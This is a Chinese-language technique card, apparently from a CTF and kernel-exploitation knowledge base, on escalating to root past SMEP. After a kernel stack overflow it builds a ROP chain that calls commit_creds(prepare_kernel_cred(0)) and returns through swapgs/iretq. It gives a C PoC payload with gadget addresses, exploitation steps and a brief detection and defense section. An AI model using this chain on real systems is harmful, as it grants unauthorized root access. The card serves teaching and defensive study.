---
id: binary-pwn-kernel-smep-bypass-kernel-rop-commit-creds
title: SMEP 开启下内核栈溢出提权：kernel ROP 调 commit_creds(prepare_kernel_cred(0)) 替代 ret2usr
type: scenario
domain: binary
path: binary/pwn/kernel
technique: kernel-rop-commit-creds-bypass-smep
tags:
- kernel
- pwn
- smep
- kernel-rop
- commit-creds
- privilege-escalation
- mitigation-bypass
- ctf
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V903
  verified_at: '2026-11-17T12:18:14+08:00'
  notes: 已对照原文核对：SMEP=CR4 bit20、ret2usr 崩溃日志 unable to execute userspace code (SMEP?) 与 CR4 0x1006f0、native_write_cr4(0x6f0) 失败尝试、pop_rdi/pop_rdx/cmp rdx,8/mov rdi,rax 搬运 gadget 与 swapgs;pop rbp;ret 0xffffffff8100a55f、iretq 0xffffffff8100c0d9、payload 顺序与原文 exploit_smep 完全一致；原文未给内核版本，affected_versions 未设；PoC 未在本机复跑（CR4 pinning 为补充解释，原文未明说）
url: /docs/binary/pwn/kernel/binary-pwn-kernel-smep-bypass-kernel-rop-commit-creds/
draft: false
kb_aliases:
- 绕过 SMEP
- SMEP bypass
- ret2usr 失败
- kernel ROP 提权
- commit_creds prepare_kernel_cred
- swapgs iretq
---

## 一句话结论

内核栈溢出已能控制返回地址、但目标开启 SMEP 时，把返回地址改成用户态提权函数（ret2usr）会在内核态执行用户页并触发 `unable to execute userspace code (SMEP?)` 崩溃；改为在返回地址放一条纯内核 gadget 链——`pop rdi; 0` → `prepare_kernel_cred(0)` → 把 rax 搬进 rdi → `commit_creds` → `swapgs; iretq` 带 iret 帧回到用户态函数——全程不执行用户页，即可在 SMEP 开启下拿到 root。

## 原理

- **SMEP 的作用**：SMEP（Supervisor Mode Execution Prevention）由 CR4 第 20 位控制；置位后 CPU 禁止 ring0 执行 U/S=1 的用户页。它类似用户态的 NX：内核态再 `ret` 到用户态 shellcode/提权函数所在地址就会触发页错误，内核打印 `unable to execute userspace code (SMEP?)` 并把进程杀掉。
- **ret2usr 为什么失效**：无 SMEP 时最省事的做法是把返回地址覆盖为 `escalate_privs`/`get_shell` 等用户态函数；该函数真正执行提权动作（如 `system("/bin/sh")`）发生在返回用户态之后，本不受 SMEP 管辖，但 CPU 必须先在内核态取指到用户页这个函数入口，SMEP 恰好拦在这一步。
- **kernel ROP 为什么可行**：ROP 链上的每个地址（gadget、`prepare_kernel_cred`、`commit_creds`）都在内核地址空间，内核态取指合法；链尾 `swapgs; iretq` 把控制权交回用户态后，用户态函数才被执行，SMEP 不再生效。
- **典型链**（本卡示例内核）：
  1. `pop rdi; ret` + 0：第一个参数置 NULL；
  2. `prepare_kernel_cred(0)`：创建具有 root 全权限的 cred，指针留在 rax；
  3. 借 `pop rdx; ret` 把 rdx 设为 8，再执行 `cmp rdx, 8; jne ...; pop rbx; pop rbp; ret`：rdx==8 使 ZF=1，`jne` 不跳；随后两条 `pop` 不改变标志位；
  4. 执行 `mov rdi, rax; jne ...; pop rbx; pop rbp; ret`：`mov` 不改变标志位，ZF 仍为 1，`jne` 依旧不跳，rdi 拿到 cred 指针，弹出两个占位后 ret；
  5. `commit_creds(cred)`：当前进程 cred 被替换为 root；
  6. `swapgs; pop rbp; ret` + `iretq` + `user_rip/user_cs/user_rflags/user_sp/user_ss`：恢复用户态 GS 并 iret 回用户态。
- **`cmp` 借标志位的原因**：没有干净的 `mov rdi, rax; ret` 时，用的搬运 gadget 自带一个条件跳转；先用一次 `cmp rdx, 8`（比较相等）制造 ZF=1，中间只插不修改标志的 `pop/mov`，即可保证两处 `jne` 都不跳转。
- **为何先试改 CR4 会失败**：理论上可用 `pop rdi; native_write_cr4` 把 CR4 写成 `0x6f0`（清 bit20）再 ret2usr，但原文实测该方式内核 panic 且 CR4 保持 `0x1006f0`（SMEP 仍启用），说明该内核的 CR4 写路径不可这样利用（新内核有 CR4 pinning 等机制），应直接走 kernel ROP。
- **链长限制**：内核栈上清 cookie/栈保护时，payload 过大会覆盖栈上其他帧的 cookie 触发 stack guard 终止，因此链要精简（原文用 60 个 qword、只覆盖到目标返回地址附近）。

## 触发条件

- 存在可控制内核栈返回地址的漏洞（典型为驱动 `write` 处理函数中的栈缓冲区溢出），且已能绕过栈 canary（如先通过同模块读接口泄露 cookie）。
- 内核开启 SMEP（CR4 bit20=1），直接 ret2usr 到用户态提权函数不可行。
- 已知目标内核基址或符号偏移（KASLR 关闭，或已泄露内核指针），能定位 `prepare_kernel_cred`、`commit_creds` 与所需 gadget。
- 目标未启用 KPTI；若 KPTI 开启，链尾需换成 KPTI trampoline 返回（见关联卡）。
- 有可用的内核 gadget：`pop rdi; ret`、`pop rdx; ret`、带条件跳转的 `mov rdi, rax` 搬运 gadget、`swapgs; pop rbp; ret`、`iretq`（objdump 全 .text 搜索，ROPgadget 可能漏掉 iretq）。

## 利用步骤

1. 确认保护：从启动参数/内核日志判断 SMEP、KPTI、KASLR 状态；先复现 ret2usr，若崩溃信息为 `unable to execute userspace code (SMEP?)` 即确认 SMEP 生效。
2. 收集 gadget 与符号：`ROPgadget --binary vmlinux` 找 `pop rdi; ret`、`pop rdx; ret`、`mov rdi, rax; jne ...; pop rbx; pop rbp; ret`、`swapgs; pop rbp; ret`；`objdump -j .text -d ./vmlinux | grep iretq` 找 iretq；从 `/proc/kallsyms`（或泄露）取 `prepare_kernel_cred`、`commit_creds`。
3. 在用户态保存返回帧：`user_cs/user_ss/user_rflags/user_sp`，并准备返回后执行的 `get_root_shell`（如 `system("/bin/sh")`）。
4. 构造 payload：`[cookie][0][0][0][pop rdi][0][prepare_kernel_cred][pop rdx][8][cmp rdx,8;jne;pop2;ret][0][0][mov rdi,rax;jne;pop2;ret][0][0][commit_creds][swapgs;pop rbp;ret][0][iretq][user_rip][user_cs][user_rflags][user_sp][user_ss]`。
5. 通过溢出入口（示例为 `write(fd, payload, sizeof(payload))`）触发，ROP 在内核态完成提权，链尾返回用户态 `get_root_shell`。
6. 验证 `getuid()==0` 并执行 `/bin/sh`。

## PoC

```c
// 示例内核上的链（偏移随目标内核而变，cookie 由前置漏洞泄露）
unsigned long payload[60];
unsigned long off = 0x80 / 8;
payload[off++] = cookie;
payload[off++] = 0; payload[off++] = 0; payload[off++] = 0;
payload[off++] = 0xffffffff81006370; // pop rdi ; ret
payload[off++] = 0;                  // rdi = 0
payload[off++] = 0xffffffff814c67f0; // prepare_kernel_cred
payload[off++] = 0xffffffff81007616; // pop rdx ; ret
payload[off++] = 8;
payload[off++] = 0xffffffff81964cc4; // cmp rdx, 8 ; jne ... ; pop rbx ; pop rbp ; ret
payload[off++] = 0; payload[off++] = 0;
payload[off++] = 0xffffffff8166ff23; // mov rdi, rax ; jne ... ; pop rbx ; pop rbp ; ret
payload[off++] = 0; payload[off++] = 0;
payload[off++] = 0xffffffff814c6410; // commit_creds
payload[off++] = 0xffffffff8100a55f; // swapgs ; pop rbp ; ret
payload[off++] = 0;
payload[off++] = 0xffffffff8100c0d9; // iretq
payload[off++] = user_rip;           // get_root_shell
payload[off++] = user_cs;
payload[off++] = user_rflags;
payload[off++] = user_sp;
payload[off++] = user_ss;
write(global_fd, payload, sizeof(payload));
```

原文在示例环境中执行后拿到 root（`uid=0 gid=0`）；PoC 未在本机复跑，地址仅示意。

## 变体与关联

- **无干净 mov rdi, rax 时的标志位技巧**：如上文 `cmp rdx, 8` 制造 ZF 再借不修改标志的 `pop/mov` 穿过 gadget 内嵌 `jne`；也可以寻找 `mov rdi, rax; call rdx` 等其它搬运 gadget，或改用 `commit_creds(init_cred)` 省掉 prepare_kernel_cred。
- **KPTI 同时开启**：链尾 `swapgs; iretq` 会因未切换页表而失败，需改用 KPTI trampoline，见 [[binary-pwn-kernel-kpti-bypass-swapgs-restore-trampoline]]。
- **SMAP 同时开启**：SMAP 限制内核态读写用户页；本链除最终 iret 帧外不访问用户内存，因此在配合 KPTI trampoline 时同样不受 SMAP 影响；但依赖用户态 fake stack 的栈迁移方式会失效（见栈迁移卡）。
- **失败尝试（CR4 改写）**：`pop rdi; native_write_cr4(0x6f0)` 清 CR4.SMEP 在原文示例内核上 panic 且 CR4 未变，不建议依赖；Windows 上的 CR4 改写思路见 [[binary-pwn-kernel-windows-smep-bypass-cr4-rop]]。
- **相关卡**：[[binary-pwn-kernel-core-stack-overflow-rop]]、[[binary-pwn-kernel-ioctl-maxbuffer-stack-read-leak-rop-commit-creds]] 提供了各自的溢出与泄露原语，本卡专注 SMEP 下的 ROP 构造。
- 边界：KASLR 未泄露、无内核基址、栈 canary 无法绕过、payload 超长触发 stack guard 时利用失败。

## 检测与防御

- 检测：内核日志出现 `unable to execute userspace code (SMEP?)`、异常 `iretq` 返回路径或 ROP gadget 地址出现在栈回溯；驱动 write/ioctl 的超长输入与内核栈溢出崩溃。
- 防御：保持 SMEP/SMAP/KPTI/KASLR 全开；内核栈加 canary 并修复溢出漏洞；限制 `/proc/kallsyms` 与 dmesg；启用 CR4 pinning 等内核加固。
